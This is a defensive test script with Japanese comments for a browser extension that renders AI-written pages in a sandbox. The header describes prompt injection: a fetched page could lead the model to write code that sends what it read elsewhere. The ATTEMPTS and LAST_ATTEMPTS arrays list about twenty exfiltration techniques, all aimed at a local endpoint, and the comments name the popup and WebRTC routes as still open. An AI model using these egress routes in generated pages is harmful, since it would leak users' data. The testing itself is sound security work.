/**
 * モデルが書いたページ（表示用の sandbox の中で動くコード）から、外へ出られる道を数える。
 *
 * なぜ要るか。ページは、取ってきたページを読んだモデルが書く。取ってきたページに命令が仕込まれていて、
 * モデルがだまされると、「読んだ内容を外へ送るコード」がページに入りうる。sandbox と CSP は、そのための壁。
 * 壁が本当に立っているかは、書いた決まりを読むだけでは分からない。だから、出ようとして確かめる。
 *
 * やり方。この PC の中に https の受け口を立てる。ページのコードから、思いつくかぎりの出方を試す。
 * 受け口に届いたものが、開いている道。外へは何も出さない。API も呼ばない。
 *
 * 結果は3つに分ける。
 *   - 閉じていなければならない道：1つでも届いたら、失敗。
 *   - 開いていると分かっている道：届いても失敗にしない。数と名前を出す（下の KNOWN_OPEN）。
 *   - 人が押したときだけ開く道（リンク）：ここでは押さないので、届かないことを確かめる。
 *
 * 測れないもの：名前を引くだけの出方（dns-prefetch）。届く先が DNS なので、この受け口には来ない。
 *
 * 動かし方：pnpm build && pnpm extension:egress
 * openssl が要る（受け口の証明書を、その場で作る）。無ければ、確かめずに終わる。
 */
import { spawn, spawnSync } from "node:child_process";
import { cpSync, existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

const CHROME =
  process.env.CHROME_PATH ?? "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome";
const BUILT = join(import.meta.dir, "../apps/extension/.output/chrome-mv3");
const PORT = 9335;
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

if (!existsSync(join(BUILT, "manifest.json"))) {
  console.error(`No build at ${BUILT}. Run: pnpm build`);
  process.exit(1);
}

/**
 * 開いていると分かっている道。閉じられたら、ここから消す（消し忘れると、下で知らせる）。
 *
 * - popup：sandbox に allow-popups を付けている。リンクを新しいタブで開く（⌘クリック）ために要る。
 *   その代わり、コードが自分で窓を開ける。拡張機能の中のページなので、Chrome の「ポップアップを止める」も効かない。
 * - webrtc：CSP の connect-src は、WebRTC を止めない。相手探し（STUN）の小包が、好きな相手に届く。
 */
const KNOWN_OPEN: Record<string, string> = {
  "/open": "window.open（popup）",
  "/a-blank": "コードが押した、新しいタブで開くリンク（popup）",
  "/webrtc-stun": "WebRTC の相手探し（STUN）",
};

/** 試す出方。名前（受け口の道）と、ページの中で動かすコード。B は受け口の場所。 */
const ATTEMPTS: [path: string, label: string, code: string][] = [
  ["/fetch", "fetch", `fetch(B + "/fetch").catch(() => {})`],
  ["/xhr", "XMLHttpRequest", `{ const x = new XMLHttpRequest(); x.open("GET", B + "/xhr"); x.send(); }`],
  ["/beacon", "sendBeacon", `navigator.sendBeacon(B + "/beacon", "x")`],
  ["/ws", "WebSocket", `new WebSocket(B.replace("https", "wss") + "/ws")`],
  ["/img", "画像（new Image）", `new Image().src = B + "/img"`],
  ["/bg", "画像（CSS の背景）", `document.body.style.backgroundImage = "url(" + B + "/bg)"`],
  ["/css", "外のスタイルシート", `{ const l = document.createElement("link"); l.rel = "stylesheet"; l.href = B + "/css"; document.head.append(l); }`],
  ["/import", "CSS の @import", `{ const s = document.createElement("style"); s.textContent = "@import url(" + B + "/import);"; document.head.append(s); }`],
  ["/font", "外の字形", `{ const s = document.createElement("style"); s.textContent = "@font-face { font-family: x; src: url(" + B + "/font); } body { font-family: x; }"; document.head.append(s); }`],
  ["/js", "外のスクリプト", `{ const s = document.createElement("script"); s.src = B + "/js"; document.head.append(s); }`],
  ["/frame", "中に置く枠（iframe）", `{ const f = document.createElement("iframe"); f.src = B + "/frame"; document.body.append(f); }`],
  ["/prefetch", "先読み（prefetch）", `{ const l = document.createElement("link"); l.rel = "prefetch"; l.href = B + "/prefetch"; document.head.append(l); }`],
  ["/video", "動画", `{ const v = document.createElement("video"); v.src = B + "/video"; document.body.append(v); }`],
  ["/object", "object", `{ const o = document.createElement("object"); o.data = B + "/object"; document.body.append(o); }`],
  ["/top", "タブ全体を移す（押していない）", `top.location.href = B + "/top"`],
  ["/a-click", "コードが押したリンク（このタブ）", `{ const a = document.createElement("a"); a.href = B + "/a-click"; document.body.append(a); a.click(); }`],
  ["/open", KNOWN_OPEN["/open"], `window.open(B + "/open")`],
  ["/a-blank", KNOWN_OPEN["/a-blank"], `{ const a = document.createElement("a"); a.href = B + "/a-blank"; a.target = "_blank"; document.body.append(a); a.click(); }`],
  ["/webrtc-stun", KNOWN_OPEN["/webrtc-stun"], `{ const pc = new RTCPeerConnection({ iceServers: [{ urls: STUN }] }); pc.createDataChannel("x"); pc.createOffer().then((o) => pc.setLocalDescription(o)).catch(() => {}); }`],
];
/** 枠ごとよそへ移る出方。1回の表示に1つしか試せないので、表示を分ける。 */
const LAST_ATTEMPTS: [path: string, label: string, code: string][] = [
  ["/form", "フォームを自分で送る", `{ const f = document.createElement("form"); f.action = B + "/form"; f.method = "GET"; const i = document.createElement("input"); i.name = "secret"; i.value = "1"; f.append(i); document.body.append(f); f.submit(); }`],
  ["/nav", "枠ごとよそへ移る（location）", `location.href = B + "/nav?secret=1"`],
];

// ---- 受け口の証明書を、その場で作る ------------------------------------------
const work = mkdtempSync(join(tmpdir(), "hp-egress-"));
const keyPath = join(work, "key.pem");
const certPath = join(work, "cert.pem");
const made = spawnSync(
  "openssl",
  ["req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", keyPath, "-out", certPath, "-days", "2",
    "-subj", "/CN=127.0.0.1", "-addext", "subjectAltName=IP:127.0.0.1"],
  { stdio: "ignore" },
);
if (made.status !== 0 || !existsSync(certPath)) {
  console.log("⚠️  openssl で証明書を作れなかった。確かめずに終わる。");
  rmSync(work, { recursive: true, force: true });
  process.exit(0);
}
// Chrome には、この証明書だけを信じさせる（証明書の確かめを丸ごと切らない）。
const spki = spawnSync(
  "sh",
  ["-c", `openssl x509 -in "${certPath}" -pubkey -noout | openssl pkey -pubin -outform der | openssl dgst -sha256 -binary | openssl base64`],
  { encoding: "utf8" },
).stdout.trim();

const hits: string[] = [];
const server = Bun.serve({
  port: 0,
  hostname: "127.0.0.1",
  tls: { key: readFileSync(keyPath), cert: readFileSync(certPath) },
  fetch(req, srv) {
    const path = new URL(req.url).pathname;
    if (srv.upgrade(req)) return;
    hits.push(path);
    return new Response("ok", { headers: { "access-control-allow-origin": "*" } });
  },
  websocket: {
    open() {
      hits.push("/ws");
    },
    message() {},
  },
});
const udp = await Bun.udpSocket({
  hostname: "127.0.0.1",
  port: 0,
  socket: {
    data() {
      hits.push("/webrtc-stun");
    },
  },
});
const B = `https://127.0.0.1:${server.port}`;
const STUN = `stun:127.0.0.1:${udp.port}`;

/** 決まりどおりの形のページ。中のコードが、出ようとする。 */
function pageCode(last?: string) {
  const tries = ATTEMPTS.map(([, , code]) => `    t(() => { ${code}; });`).join("\n");
  return `import React, { useEffect } from "react";
export default function PersonalizedHomepage() {
  useEffect(() => {
    const B = ${JSON.stringify(B)};
    const STUN = ${JSON.stringify(STUN)};
    const t = (f) => { try { f(); } catch (e) {} };
${tries}
    ${last ? `setTimeout(() => t(() => { ${last}; }), 1200);` : ""}
  }, []);
  return (
    <div className="g-page">
      <section className="g-block">
        <h3>出口の確かめ</h3>
        <ul><li><a href={${JSON.stringify(`${B}/link`)}}>押していないリンク</a><img src={${JSON.stringify(`${B}/img-tag`)}} /></li></ul>
      </section>
    </div>
  );
}`;
}

async function getJson(path: string) {
  return (await fetch(`http://127.0.0.1:${PORT}${path}`)).json() as Promise<any>;
}
async function cdp(wsUrl: string) {
  const ws = new WebSocket(wsUrl);
  await new Promise((res, rej) => {
    ws.onopen = res;
    ws.onerror = rej;
  });
  let id = 0;
  const waiters = new Map<number, (v: any) => void>();
  ws.onmessage = (e) => {
    const msg = JSON.parse(String(e.data));
    if (msg.id && waiters.has(msg.id)) {
      waiters.get(msg.id)!(msg);
      waiters.delete(msg.id);
    }
  };
  const send = (method: string, params: unknown = {}) =>
    new Promise<any>((res) => {
      const n = ++id;
      waiters.set(n, res);
      ws.send(JSON.stringify({ id: n, method, params }));
    });
  return {
    send,
    close: () => ws.close(),
    async evaluate<T>(expression: string): Promise<T> {
      const r = await send("Runtime.evaluate", { expression, awaitPromise: true, returnByValue: true });
      const ex = r.result?.exceptionDetails;
      if (ex) throw new Error(ex.exception?.description ?? JSON.stringify(ex));
      return r.result?.result?.value as T;
    },
  };
}

// どこかで返事を待ったまま固まったら、Chrome を残さずに終わる。
const watchdog = setTimeout(() => {
  console.error("\n❌ 2分たっても終わらない。止める。");
  chrome.kill("SIGKILL");
  process.exit(1);
}, 120_000);

let failures = 0;
const check = (label: string, pass: boolean, extra?: string) => {
  console.log(`${pass ? "✅" : "❌"} ${label}${extra ? ` — ${extra}` : ""}`);
  if (!pass) failures++;
};

const profile = join(work, "profile");
const ext = join(work, "ext");
cpSync(BUILT, ext, { recursive: true });
const chrome = spawn(
  CHROME,
  [
    "--headless=new",
    "--disable-gpu",
    "--no-first-run",
    "--no-default-browser-check",
    "--enable-unsafe-extension-debugging",
    `--ignore-certificate-errors-spki-list=${spki}`,
    `--remote-debugging-port=${PORT}`,
    `--user-data-dir=${profile}`,
    "about:blank",
  ],
  { stdio: "ignore" },
);

try {
  let version: any;
  for (let i = 0; i < 80 && !version; i++) {
    try {
      version = await getJson("/json/version");
    } catch {
      await sleep(250);
    }
  }
  if (!version) throw new Error("Chrome devtools endpoint never came up");
  console.log(`   ${version.Browser}\n`);

  const browser = await cdp(version.webSocketDebuggerUrl);
  const extId: string | undefined = (await browser.send("Extensions.loadUnpacked", { path: ext })).result?.id;
  if (!extId) throw new Error("拡張機能を読み込めない");
  await sleep(1200);

  const first = (await getJson("/json/list")).find((t: any) => t.type === "page");
  const page = await cdp(first.webSocketDebuggerUrl);
  await page.send("Page.enable");
  await page.send("Page.navigate", { url: `chrome-extension://${extId}/newtab.html` });
  await sleep(2000);

  // 受け口が生きていることを、先に確かめる。死んでいたら、「何も届かない」は何の証拠にもならない。
  const control = await page.evaluate<string>(
    `fetch(${JSON.stringify(B)} + "/control").then(() => "ok", (e) => String(e))`,
  );
  check("the local endpoint is reachable from an ordinary extension page (so silence means blocked)", control === "ok", control);

  /** ページを1回表示して、届いた道と、表示された字を返す。 */
  const show = async (last?: string) => {
    hits.length = 0;
    await page.evaluate(`chrome.storage.local.set({
      apiKey: "sk-ant-placeholder",
      autoRebuild: false,
      homepageData: { code: ${JSON.stringify(pageCode(last))}, timestamp: new Date().toISOString() },
    })`);
    await page.send("Page.reload");
    await sleep(1500);
    let text = "";
    const frame = (await getJson("/json/list")).find(
      (t: any) => t.type === "iframe" && t.url === `chrome-extension://${extId}/preview.html`,
    );
    if (frame) {
      const f = await cdp(frame.webSocketDebuggerUrl);
      for (let i = 0; i < 12 && !text.includes("出口の確かめ"); i++) {
        text = await f.evaluate<string>("document.body.innerText").catch(() => "");
        if (!text.includes("出口の確かめ")) await sleep(250);
      }
      f.close();
    }
    await sleep(3500);
    return { reached: [...new Set(hits)].filter((p) => p !== "/favicon.ico"), text };
  };

  const main = await show();
  check("the page itself still renders (the attempts ran inside a working page)", main.text.includes("出口の確かめ"), main.text.replace(/\s+/g, " ").slice(0, 30));

  const reached = new Set(main.reached);
  for (const [path, , code] of LAST_ATTEMPTS) {
    for (const p of (await show(code)).reached) if (p === path) reached.add(p);
  }

  const all = [...ATTEMPTS, ...LAST_ATTEMPTS, ["/img-tag", "画像（img の札）", ""] as [string, string, string]];
  const mustBeClosed = all.filter(([path]) => !(path in KNOWN_OPEN));
  const leaked = mustBeClosed.filter(([path]) => reached.has(path));
  check(
    `page code cannot reach the outside on its own: ${mustBeClosed.length} ways tried, none got out`,
    leaked.length === 0,
    leaked.length ? `届いた：${leaked.map(([, label]) => label).join("、")}` : `試した：${mustBeClosed.map(([, label]) => label).join("、")}`,
  );
  check("a link nobody pressed goes nowhere", !reached.has("/link"));

  const open = Object.keys(KNOWN_OPEN).filter((path) => reached.has(path));
  const closedNow = Object.keys(KNOWN_OPEN).filter((path) => !reached.has(path));
  console.log(
    `\n   開いていると分かっている道（${open.length}）：${open.map((p) => KNOWN_OPEN[p]).join("、") || "無し"}`,
  );
  if (closedNow.length) {
    // 閉じたのに「開いている」と書いたままだと、この確かめが守りを見張らなくなる。
    check(
      "the list of known-open ways is up to date",
      false,
      `もう届かない：${closedNow.map((p) => KNOWN_OPEN[p]).join("、")}。KNOWN_OPEN から消す`,
    );
  }

  // ---- リンクは、人が押せば、いままでどおり開く -----------------------------------
  // 塞ぎすぎて、ページがただの絵になっていないかを見る。最後にやる（このタブが、受け口へ移るから）。
  // 「人が押した」は、Chrome に「これは人の操作」と印を付けさせて、リンクを押すことで作る（userGesture）。
  // 同じ押し方でも、印が無ければ移れないことは、上の「コードが押したリンク」で確かめてある。
  await show();
  const frame = (await getJson("/json/list")).find(
    (t: any) => t.type === "iframe" && t.url === `chrome-extension://${extId}/preview.html`,
  );
  hits.length = 0;
  if (frame) {
    const f = await cdp(frame.webSocketDebuggerUrl);
    // 返事は待たない。押した瞬間にタブごと移るので、返事が来ないことがある。
    void f.send("Runtime.evaluate", { expression: `document.querySelector("a").click()`, userGesture: true });
    for (let i = 0; i < 24 && !hits.includes("/link"); i++) await sleep(250);
  }
  check(
    "a link a person presses still opens (the whole tab goes there)",
    hits.includes("/link"),
    frame ? undefined : "preview の枠が見つからない",
  );

  page.close();
  browser.close();
} catch (err) {
  console.error(`\n❌ ${err instanceof Error ? err.message : err}`);
  failures++;
} finally {
  clearTimeout(watchdog);
  chrome.kill("SIGKILL");
  server.stop(true);
  udp.close();
  await sleep(300);
  rmSync(work, { recursive: true, force: true });
}

console.log(`\n${failures === 0 ? "\x1b[32mEGRESS VERIFIED\x1b[0m" : `\x1b[31m${failures} check(s) failed\x1b[0m`}`);
process.exit(failures === 0 ? 0 : 1);
